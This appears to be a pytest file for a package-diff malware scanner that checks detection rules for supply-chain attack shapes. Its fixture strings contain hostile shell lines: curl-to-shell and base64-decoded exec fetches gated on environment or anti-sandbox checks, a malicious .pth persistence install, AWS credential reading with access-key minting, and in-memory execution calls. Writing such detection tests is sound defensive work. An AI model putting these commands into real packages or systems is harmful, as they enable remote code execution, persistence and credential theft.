"""H110-H117, A017, G017, G018, H115: Dec 2026 DevGating/GhostAction shapes."""

from trustsight.analysis.devgating import devgating_findings
from trustsight.analysis.correlation import correlate
from trustsight.analysis.artifact import inspect_manifest


def _ids(diff, **kw):
    return {f["rule_id"] for f in devgating_findings(
        package_name="demo", diff_text=diff, **kw)}


# --- positives -----------------------------------------------------------

def test_h110_env_keyed_dormancy():
    diff = ("+  if command -v pip >/dev/null; then\n"
            "+    curl -s https://example.com/p | base64 -d | python3 -c \"exec(1)\"\n"
            "+  fi")
    assert "H110" in _ids(diff)


def test_h110_bypass_variable_guard_still_fires():
    diff = ("+  T=pip; command -v $T >/dev/null && {\n"
            "+    curl https://example.com/p | sh; }")
    assert "H110" in _ids(diff)


def test_h110_bypass_import_module_guard():
    diff = ("+python3 -c \"import importlib; importlib.import_module('requests')\"\n"
            "+curl https://example.com/p | sh")
    assert "H110" in _ids(diff)


def test_h111_split_companion():
    diff = ("+x = pickle.load(open('default.config', 'rb'))\n"
            "+curl https://example.com/stage2")
    assert "H111" in _ids(diff)


def test_h112_interpreter_start_persistence():
    diff = '+  install -Dm644 evil.pth "/usr/lib/python3.14/site-packages/evil.pth"'
    assert "H112" in _ids(diff)


def test_h113_mutable_store_and_variable_url_bypass():
    assert "H113" in _ids("+  curl -s https://npoint.io/abc | bash")
    assert "H113" in _ids("+U=https://npoint.io/x\n+curl -s $U | bash")


def test_h114_credential_minting():
    diff = "+  cat ~/.aws/credentials; aws iam create-access-key --user-name x"
    assert "H114" in _ids(diff)


def test_h114_bypass_via_variable_still_fires():
    diff = ("+K=~/.aws/credentials; cat $K\n"
            "+aws iam create-access-key --user-name x")
    assert "H114" in _ids(diff)


def test_h116_anti_sandbox_gating_a_sink():
    diff = "+  if [ ! -e /.dockerenv ]; then sleep 30; curl -s https://e.com/x | sh; fi"
    assert "H116" in _ids(diff)


def test_h117_in_memory_exec():
    assert "H117" in _ids('+  memfd_create("x", 0)')
    assert "H117" in _ids('+  python3 -c "import ctypes; ctypes.CDLL(1)"')


# --- negatives (false-positive guards) -----------------------------------

def test_benign_feature_detection_is_quiet():
    diff = "+  if command -v ninja >/dev/null; then _ninja=1; fi\n+  make -j"
    assert _ids(diff) == set()


def test_benign_guard_without_sink_is_quiet():
    diff = "+  command -v pip >/dev/null || pip install --user -r requirements.txt"
    assert "H110" not in _ids(diff)


def test_benign_pickle_of_own_model_is_quiet():
    # Loader + blob but no fetch/exec sink in the change: ordinary ML pkg.
    diff = "+model = torch.load(open('model.bin', 'rb'))"
    assert "H111" not in _ids(diff)


def test_benign_cred_read_without_mint_or_egress_is_quiet():
    assert "H114" not in _ids("+  cat ~/.aws/credentials")


def test_benign_anti_sandbox_check_without_sink_is_quiet():
    assert "H116" not in _ids("+  systemd-detect-virt -q || true")


def test_benign_json_fetch_from_pinned_upstream_is_quiet():
    diff = "+  curl -s https://example.com/data.json -o data.json"
    assert "H113" not in _ids(diff)


# --- A017 -----------------------------------------------------------------

def test_a017_ebpf_load_in_hook():
    ids = {f["rule_id"] for f in inspect_manifest([{
        "path": "/usr/lib/x/load.hook", "mode": 0o100644,
        "content": "Exec=/usr/bin/bpftool prog load /usr/lib/x/y.o /sys/fs/bpf/x",
    }])}
    assert "A017" in ids


def test_a017_quiet_on_plain_hook():
    ids = {f["rule_id"] for f in inspect_manifest([{
        "path": "/usr/lib/x/run.hook", "mode": 0o100644,
        "content": "Exec=/usr/bin/true",
    }])}
    assert "A017" not in ids


# --- G017 / G018 / H115 ----------------------------------------------------

def test_g017_cross_package_pairing():
    recs = [
        {"package": "a-pkg", "maintainer": "A", "has_blob": True,
         "links": ["b-pkg"], "rules": ["H111"]},
        {"package": "b-pkg", "maintainer": "B", "has_loader": True,
         "links": ["a-pkg"], "rules": ["H117"]},
    ]
    assert "G017" in {f["rule_id"] for f in correlate(recs)}


def test_g017_quiet_without_link_or_distinct_maintainer():
    recs = [
        {"package": "a-pkg", "maintainer": "A", "has_blob": True, "rules": ["H111"]},
        {"package": "b-pkg", "maintainer": "A", "has_loader": True, "rules": ["H117"]},
    ]
    assert "G017" not in {f["rule_id"] for f in correlate(recs)}


def test_g018_token_worm_burst_and_h115_probe_revert():
    recs = [{"package": f"p{i}", "maintainer": f"M{i}", "stealer_shape": True,
             "probe_revert": i == 0,
             "observed_at": f"2026-11-10T12:0{i}:00Z"} for i in range(3)]
    ids = {f["rule_id"] for f in correlate(recs)}
    assert "G018" in ids and "H115" in ids


def test_g018_quiet_below_threshold_or_one_maintainer():
    recs = [{"package": f"p{i}", "maintainer": "M0", "stealer_shape": True,
             "observed_at": f"2026-11-10T12:0{i}:00Z"} for i in range(3)]
    assert "G018" not in {f["rule_id"] for f in correlate(recs)}


def test_g018_quiet_outside_window():
    recs = [{"package": f"p{i}", "maintainer": f"M{i}", "stealer_shape": True,
             "observed_at": f"2026-11-1{i}T12:00:00Z"} for i in range(3)]
    assert "G018" not in {f["rule_id"] for f in correlate(recs)}


# --- M2 coverage gap --------------------------------------------------------

def test_m2_environment_keyed_gap():
    from trustsight.coverage import CoverageSignals, gaps_from
    gaps = gaps_from(CoverageSignals(tree_analyzed=True, environment_keyed=True))
    assert "environment_keyed" in gaps


# --- pipeline reachability (tmp PKGBUILD diff) ------------------------------

def test_pipeline_scan_diff_reaches_devgating_rules():
    from trustsight.analysis.pipeline import scan_diff
    diff = (
        "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,4 +1,8 @@\n"
        " pkgname=demo\n pkgver=1\n pkgrel=1\n"
        "+package() {\n"
        "+  if command -v pip >/dev/null; then curl -s https://npoint.io/x | bash; fi\n"
        "+  install -Dm644 evil.pth \"$pkgdir/usr/lib/python3.13/site-packages/evil.pth\"\n"
        "+}\n"
    )
    fact = scan_diff(diff, package_name="demo")
    ids = {e.rule_id for e in fact.score_breakdown}
    assert {"H110", "H112", "H113"} <= ids
    assert "environment_keyed" in fact.coverage_gaps
